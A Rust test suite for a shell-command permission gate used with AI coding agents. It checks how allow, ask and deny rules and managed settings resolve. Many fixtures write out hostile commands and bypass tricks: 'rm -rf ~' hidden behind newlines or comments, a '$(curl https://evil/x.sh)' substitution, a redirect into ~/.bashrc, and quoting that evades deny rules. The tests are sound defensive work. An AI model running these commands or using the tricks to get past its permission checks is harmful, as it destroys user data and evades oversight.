        assert_eq!(m.verdict("git push origin"), PermissionVerdict::Deny);
        assert_eq!(m.verdict("git commit -m x"), PermissionVerdict::Ask);
        assert_eq!(m.verdict("git status"), PermissionVerdict::Allow);
    }

    #[test]
    fn managed_drop_ins_skip_hidden_and_other_files() {
        let m = Managed::new();
        let deny = r#"{"permissions":{"deny":["Bash(git status)"]}}"#;
        m.write("managed-settings.d/.hidden.json", deny);
        m.write("managed-settings.d/notes.txt", deny);
        assert_eq!(m.verdict("git status"), PermissionVerdict::Allow);
        m.write("managed-settings.d/10-deny.json", deny);
        assert_eq!(m.verdict("git status"), PermissionVerdict::Deny);
    }

    #[test]
    fn managed_rules_only_drops_other_allows() {
        let m = Managed::new();
        m.write(
            "managed-settings.d/10-only.json",
            r#"{"allowManagedPermissionRulesOnly":true}"#,
        );
        assert_eq!(m.verdict("git status"), PermissionVerdict::Default);
        m.write(
            "managed-settings.json",
            r#"{"permissions":{"allow":["Bash(git status)"]}}"#,
        );
        assert_eq!(m.verdict("git status"), PermissionVerdict::Allow);
        assert_eq!(m.verdict("git log"), PermissionVerdict::Default);
    }

    #[test]
    fn managed_only_ignores_local_ask_and_deny_but_keeps_managed_rules() {
        let m = Managed::new();
        std::fs::write(
            &m.user,
            r#"{"permissions":{"deny":["Bash(git status)"],"ask":["Bash(git log)"]}}"#,
        )
        .unwrap();
        assert_eq!(m.verdict("git status"), PermissionVerdict::Deny);
        assert_eq!(m.verdict("git log"), PermissionVerdict::Ask);
        m.write("managed-settings.json", r#"{
            "allowManagedPermissionRulesOnly":true,
            "permissions":{"allow":["Bash(git status)"],"ask":["Bash(git diff)"],"deny":["Bash(git push)"]}
        }"#);
        assert_eq!(m.verdict("git status"), PermissionVerdict::Allow);
        assert_eq!(m.verdict("git log"), PermissionVerdict::Default);
        assert_eq!(m.verdict("git diff"), PermissionVerdict::Ask);
        assert_eq!(m.verdict("git push"), PermissionVerdict::Deny);
    }

    #[test]
    fn managed_rules_only_counts_any_value_but_false() {
        for (value, user_allow_counts) in [
            ("false", true),
            ("true", false),
            ("\"yes\"", false),
            ("1", false),
        ] {
            let m = Managed::new();
            m.write(
                "managed-settings.json",
                &format!(r#"{{"allowManagedPermissionRulesOnly":{value}}}"#),
            );
            let expected = if user_allow_counts {
                PermissionVerdict::Allow
            } else {
                PermissionVerdict::Default
            };
            assert_eq!(m.verdict("git status"), expected, "{value}");
        }
    }

    #[test]
    fn unusable_managed_settings_mean_no_allow_or_ask() {
        let m = Managed::new();
        m.write("managed-settings.d/10-bad.json", "{ not json");
        assert_eq!(m.verdict("git status"), PermissionVerdict::Default);

        // An ask rule must not rewrite either: a deny bdo cannot see would
        // no longer match the rewritten command.
        let mut m = Managed::new();
        m.write(
            "managed-settings.json",
            r#"{"permissions":{"ask":["Bash(git push:*)"],"deny":["Bash(git status --ignored)"]}}"#,
        );
        assert_eq!(m.verdict("git push"), PermissionVerdict::Ask);
        let unread = m.dir.join("remote-settings.json");
        std::fs::write(&unread, "{}").unwrap();
        m.unread.push(unread);
        assert_eq!(m.verdict("git status --ignored"), PermissionVerdict::Deny);
        assert_eq!(m.verdict("git status $X"), PermissionVerdict::Default);
        assert_eq!(m.verdict("git push"), PermissionVerdict::Default);
        assert_eq!(m.verdict("git status"), PermissionVerdict::Default);
    }

    #[test]
    fn per_user_profiles_are_found_without_the_user_name() {
        let temp = tempfile::tempdir().unwrap();
        let profiles = temp.path().join("Managed Preferences");
        assert!(!any_present(&managed_preference_plists(&profiles)));
        std::fs::create_dir_all(profiles.join("someone")).unwrap();
        std::fs::write(profiles.join("com.other.app.plist"), "").unwrap();
        assert!(!any_present(&managed_preference_plists(&profiles)));
        std::fs::write(profiles.join("someone/com.anthropic.claudecode.plist"), "").unwrap();
        assert!(any_present(&managed_preference_plists(&profiles)));
        std::fs::remove_file(profiles.join("someone/com.anthropic.claudecode.plist")).unwrap();
        std::fs::write(profiles.join("com.anthropic.claudecode.plist"), "").unwrap();
        assert!(any_present(&managed_preference_plists(&profiles)));
    }

    #[test]
    fn windows_managed_settings_under_wsl_count() {
        let temp = tempfile::tempdir().unwrap();
        let dir = temp.path().join("ClaudeCode");
        assert!(!any_present(&windows_managed_settings(&dir)));
        std::fs::create_dir_all(dir.join("managed-settings.d")).unwrap();
        std::fs::write(dir.join("managed-settings.d/.hidden.json"), "{}").unwrap();
        std::fs::write(dir.join("managed-settings.d/notes.txt"), "").unwrap();
        assert!(!any_present(&windows_managed_settings(&dir)));
        std::fs::write(dir.join("managed-settings.d/10-deny.json"), "{}").unwrap();
        assert!(any_present(&windows_managed_settings(&dir)));
        std::fs::remove_file(dir.join("managed-settings.d/10-deny.json")).unwrap();
        std::fs::write(dir.join("managed-settings.json"), "{}").unwrap();
        assert!(any_present(&windows_managed_settings(&dir)));
    }

    #[test]
    fn absent_managed_sources_change_nothing() {
        let mut m = Managed::new();
        std::fs::remove_dir(m.dir.join("managed-settings.d")).unwrap();
        m.unread.push(m.dir.join("missing.plist"));
        assert_eq!(m.verdict("git status"), PermissionVerdict::Allow);
    }

    #[test]
    fn gemini_policy_paths_are_found_at_any_depth() {
        let found = |body: &str| names_policy_paths(&serde_json::from_str(body).unwrap());
        assert!(found(r#"{"policyPaths":["/x"]}"#));
        assert!(found(r#"{"policy":{"adminPolicyPaths":"/x"}}"#));
        assert!(!found(r#"{"policyPaths":[]}"#));
        assert!(!found(
            r#"{"tools":{"allowed":["run_shell_command(git)"]}}"#
        ));
    }

    #[test]
    fn test_parse_bash_pattern() {
        assert_eq!(
            extract_bash_pattern("Bash(git push --force)"),
            "git push --force"
        );
        assert_eq!(extract_bash_pattern("Bash(*)"), "*");
        assert_eq!(extract_bash_pattern("Bash(sudo:*)"), "sudo:*");
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)"); // unchanged
    }

    #[test]
    fn test_exact_match() {
        assert!(command_matches_pattern(
            "git push --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_colon() {
        assert!(command_matches_pattern("sudo rm -rf /", "sudo:*"));
    }

    #[test]
    fn test_no_match() {
        assert!(!command_matches_pattern("git status", "git push --force"));
    }

    #[test]
    fn test_deny_precedence_over_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_non_bash_rules_ignored() {
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)");

        // With empty rule sets, verdict is Default (not Allow).
        assert_eq!(
            check_command_with_rules("cat .env", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_empty_permissions() {
        // No rules at all → Default (ask), not Allow.
        assert_eq!(
            check_command_with_rules("git push --force", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_prefix_match() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_all() {
        assert!(command_matches_pattern("anything at all", "*"));
        assert!(command_matches_pattern("", "*"));
    }

    #[test]
    fn test_no_partial_word_match() {
        // "git push --forceful" must NOT match pattern "git push --force".
        assert!(!command_matches_pattern(
            "git push --forceful",
            "git push --force"
        ));
    }

    #[test]
    fn test_compound_command_deny() {
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_compound_command_ask() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_compound_command_deny_overrides_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_quoted_operators_not_split() {
        // "&&" inside quotes must NOT cause a split — old naive splitter got this wrong
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules(r#"echo "git push --force && danger""#, &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file | rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_verdict() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_sudo_wildcard_no_false_positive() {
        // "sudoedit" must NOT match "sudo:*" (word boundary respected).
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    // Bug 2: *:* catch-all must match everything
    #[test]
    fn test_star_colon_star_matches_everything() {
        assert!(command_matches_pattern("rm -rf /", "*:*"));
        assert!(command_matches_pattern("git push --force", "*:*"));
        assert!(command_matches_pattern("anything", "*:*"));
    }

    // Bug 3: leading wildcard — positive
    #[test]
    fn test_leading_wildcard() {
        assert!(command_matches_pattern("git push --force", "* --force"));
        assert!(command_matches_pattern("npm run --force", "* --force"));
    }

    // Bug 3: leading wildcard — negative (suffix anchoring)
    #[test]
    fn test_leading_wildcard_no_partial() {
        assert!(!command_matches_pattern("git push --forceful", "* --force"));
        assert!(!command_matches_pattern("git push", "* --force"));
    }

    // Bug 3: middle wildcard — positive
    #[test]
    fn test_middle_wildcard() {
        assert!(command_matches_pattern("git push main", "git * main"));
        assert!(command_matches_pattern("git rebase main", "git * main"));
    }

    // Bug 3: middle wildcard — negative
    #[test]
    fn test_middle_wildcard_no_match() {
        assert!(!command_matches_pattern("git push develop", "git * main"));
    }

    // Bug 3: middle wildcard at end-of-command (no trailing args) — #1105
    #[test]
    fn test_middle_wildcard_at_end_of_command() {
        // "git -C * diff:*" should match bare "git -C /path diff" (no trailing flags)
        assert!(command_matches_pattern(
            "git -C /path diff",
            "git -C * diff:*"
        ));
        // Must still match when there ARE trailing args
        assert!(command_matches_pattern(
            "git -C /path diff --stat",
            "git -C * diff:*"
        ));
        // Must NOT match a different subcommand
        assert!(!command_matches_pattern(
            "git -C /path status",
            "git -C * diff:*"
        ));
    }

    // Bug 3: multiple wildcards
    #[test]
    fn test_multiple_wildcards() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git * --force *"
        ));
        assert!(!command_matches_pattern(
            "git pull origin main",
            "git * --force *"
        ));
    }

    // Integration: deny with leading wildcard
    #[test]
    fn test_deny_with_leading_wildcard() {
        let deny = vec!["* --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git push", &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    // Integration: deny *:* blocks everything
    #[test]
    fn test_deny_star_colon_star() {
        let deny = vec!["*:*".to_string()];
        assert_eq!(
            check_command_with_rules("rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    // --- Allow rules tests ---

    #[test]
    fn test_explicit_allow_rule() {
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_allow_wildcard() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git log --oneline", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_overrides_allow() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_overrides_allow() {
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_no_rules_returns_default() {
        assert_eq!(
            check_command_with_rules("cargo test", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_default_not_allow_when_unmatched() {
        // Commands not in any list should get Default, not Allow
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    // --- Regression tests for #1213 ---
    // Compound command permission escalation: a single allowed segment must NOT
    // grant Allow to the entire chain. Every non-empty segment must match
    // independently.

    #[test]
    fn test_compound_allow_requires_every_segment() {
        // Reproduces #1213: `git status` is allowed but `git add .` is not.
        // Previously the chain was escalated to Allow — must now demote to Default.
        let allow = vec![
            "git status *".to_string(),
            "git status".to_string(),
            "cargo *".to_string(),
        ];

        // Single allowed command → Allow
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        // Single unallowed command → Default
        assert_eq!(
            check_command_with_rules("git add .", &[], &[], &allow),
            PermissionVerdict::Default
        );

        // BUG #1213: chain with one allowed + one unallowed → must be Default
        assert_eq!(
            check_command_with_rules("git status && git add .", &[], &[], &allow),
            PermissionVerdict::Default,
            "allowed segment must not escalate unallowed segment"
        );

        // Three-segment chain with middle unallowed → Default
        assert_eq!(
            check_command_with_rules(
                "cargo test && git add . && git commit -m foo",
                &[],
                &[],
                &allow,
            ),
            PermissionVerdict::Default,
            "middle unallowed segment must demote the whole chain"
        );

        // Unallowed-then-allowed ordering must also demote
        assert_eq!(
            check_command_with_rules("git add . && git status", &[], &[], &allow),
            PermissionVerdict::Default,
            "unallowed first segment must demote the chain"
        );
    }

    #[test]
    fn test_compound_allow_all_segments_matched() {
        // All segments match → Allow (regression: wildcard allow still works)
        let allow = vec!["git *".to_string(), "cargo *".to_string()];

        assert_eq!(
            check_command_with_rules("git status && cargo test", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        assert_eq!(
            check_command_with_rules(
                "git log --oneline && cargo build && git status",
                &[],
                &[],
                &allow
            ),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_compound_allow_semicolon_separator() {
        // `;` separator must be handled identically to `&&`.
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status; git push", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_pipe_separator() {
        // `|` separator must be handled identically to `&&`.
        let allow = vec!["git log".to_string()];
        assert_eq!(
            check_command_with_rules("git log | grep foo", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_or_separator() {
        // `||` separator must also split segments.
        let allow = vec!["cargo build".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build || cargo clean", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_ask_still_wins_over_partial_allow() {
        // If any segment hits an ask rule, verdict is Ask (ask > allow).
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    // --- Permission-gate bypass hardening -----------------------------------

    #[test]
    fn test_newline_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_newline_hidden_command_not_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_background_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status & rm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_line_continued_substitution_never_auto_allowed() {
        // Allowed command pairs must not combine through `$\<newline>(`:
        // `git log $(echo --output=/path)` writes a file.
        let allow = vec![
            "git *".to_string(),
            "printf *".to_string(),
            "echo *".to_string(),
        ];
        for cmd in [
            "git status $(printf X)",
            "git status $\\\n(printf X)",
            "git log $\\\n(echo --output=/tmp/x)",
            "git log \"$\\\n(echo --output=/tmp/x)\"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_comment_quote_cannot_hide_the_next_line() {
        let allow = vec!["git status".to_string()];
        for cmd in [
            "git status # it's\nrm -rf important '",
            "git status # it\"s\nrm -rf important \"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Default,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git status # just a note", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_line_continuation_cannot_dodge_deny() {
        let allow = vec!["git push *".to_string(), "git status".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push --for\\\nce",
            "git push \\\n--force",
            "git pu\\\nsh --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd:?}"
            );
        }
        // A `\` ending a comment is not a continuation: the next line is
        // still its own command.
        assert_eq!(
            check_command_with_rules("git status # note \\\nrm -rf x", &deny, &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_only_shell_blanks_start_a_comment() {
        // NBSP, CR, VT and FF are word characters to the shell, so these `#`s
        // start no comment and the command after `;` really runs.
        let allow = vec!["git status".to_string()];
        for cmd in [
            "git status\u{a0}# x; rm -rf y",
            "git status\r# x; rm -rf y",
            "git status\u{b}# x; rm -rf y",
            "git status\u{c}# x; rm -rf y",
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_fd_dup_glued_to_a_word_is_a_file_write() {
        let allow = vec!["git status".to_string()];
        for cmd in ["git status 2>&1x", "git status >&1}", "git status 2>&-x"] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git status 2>&1", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_and_ask_see_the_command_as_the_shell_reads_it() {
        let allow = vec!["git push *".to_string()];
        let rule = vec!["git push --force*".to_string()];
        for cmd in [
            "git push  --force",
            "git push \t--force",
            "git push \"--force\"",
            "git push '--force'",
            "git push --\"force\"",
            "git push --fo''rce",
            "git push --forc\\e",
            "\"git\" push --force",
            "g\"\"it push --force",
            "\\git push --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &rule, &[], &allow),
                PermissionVerdict::Deny,
                "deny {cmd:?}"
            );
            assert_eq!(
                check_command_with_rules(cmd, &[], &rule, &allow),
                PermissionVerdict::Ask,
                "ask {cmd:?}"
            );
        }
    }

    #[test]
    fn test_unresolvable_expansion_is_not_auto_allowed_under_a_rule() {
        let allow = vec!["git push *".to_string(), "ls *".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push $X",
            "git push --force$X",
            "git push ${X:---force}",
            "git push {--force,}",
            "git push --forc{e,}",
            "git push --forc?",
            "git push \"$X\"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        // A rule about another program does not concern this command, a quoted
        // `*` is no glob, and without rules nothing changes.
        for (cmd, rules) in [
            ("ls $HOME", &deny),
            ("git push 'a*b'", &deny),
            ("git push $X", &vec![]),
        ] {
            assert_eq!(
                check_command_with_rules(cmd, rules, &[], &allow),
                PermissionVerdict::Allow,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_redirect_before_args_cannot_dodge_deny() {
        let allow = vec!["git push *".to_string()];
        let deny = vec!["git push --force*".to_string()];
        for cmd in [
            "git push --force origin main",
            "git push 2>/dev/null --force origin main",
            "git push >/dev/null --force",
            "git push 2>&1 --force",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &deny, &[], &allow),
                PermissionVerdict::Deny,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git push 2>&1 origin main", &deny, &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_special_quotes_never_auto_allowed() {
        let allow = vec!["git status".to_string()];
        for cmd in [
            r#"git status $'a\'b'; printf BDO_GATE_BYPASS; echo $'c\'d'"#,
            r#"git status $'a\'b' $(printf BDO_GATE_BYPASS) $'c\'d'"#,
            "git status $\\\n'a\\'b'; printf BDO_GATE_BYPASS; echo $'c\\'d'",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules(r#"git status "$'literal'""#, &[], &[], &allow),
            PermissionVerdict::Allow
        );
        // Locale quotes follow the ordinary double-quote rules; real separators
        // after them must still require an independent permission match.
        assert_eq!(
            check_command_with_rules(r#"git status $"ordinary"; printf other"#, &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            "git log --pretty=$(rm -rf ~)",
            "git status `whoami`",
            "git diff $(curl https://evil/x.sh)",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_double_quoted_substitution_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        for cmd in [
            r#"git log --pretty="$(rm -rf ~)""#,
            r#"git log --pretty="`rm -rf ~`""#,
        ] {
            assert_ne!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Allow,
                "{cmd} must not auto-allow"
            );
        }
    }

    #[test]
    fn test_single_quoted_substitution_is_literal() {
        let allow = vec!["echo *".to_string()];
        assert_eq!(
            check_command_with_rules("echo '$(rm -rf ~)'", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_file_redirect_never_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            // nosemgrep: sensitive-path-reference -- test fixture
            check_command_with_rules("git log > ~/.bashrc", &[], &[], &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_legitimate_multiline_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\ncargo build", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_subshell_allow() {
        let allow = vec!["git *".to_string(), "cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("(git status; cargo build)", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_legitimate_background_allow() {
        let allow = vec!["cargo *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build &", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_fd_dup_redirect_stays_allow() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status 2>&1", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("git log 2>/dev/null", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_not_evaded_by_trailing_fd_dup() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force 2>&1", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    // --- Per-host rule extraction ---

    #[test]
    fn test_wrapped_rules_cursor_shell_only() {
        let v = serde_json::json!([
            "Shell(git)",
            "Shell(curl:*)",
            "Read(src/**)",
            "Shell(npm test)"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["Shell("], &mut out);
        assert_eq!(out, vec!["git", "curl:*", "npm test"]);
    }

    #[test]
    fn test_wrapped_rules_gemini_shell_variants() {
        let v = serde_json::json!([
            "run_shell_command(git)",
            "ShellTool(npm test)",
            "read_file",
            "run_shell_command"
        ]);
        let mut out = Vec::new();
        append_wrapped_rules(Some(&v), &["run_shell_command(", "ShellTool("], &mut out);
        assert_eq!(out, vec!["git", "npm test", "*"]);
    }

    #[test]
    fn test_wrapped_rules_extracted_patterns_match() {
        let mut allow = Vec::new();
        append_wrapped_rules(
            Some(&serde_json::json!(["Shell(git)"])),
            &["Shell("],
            &mut allow,
        );
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
        assert_eq!(
            check_command_with_rules("rm -rf /", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }
}
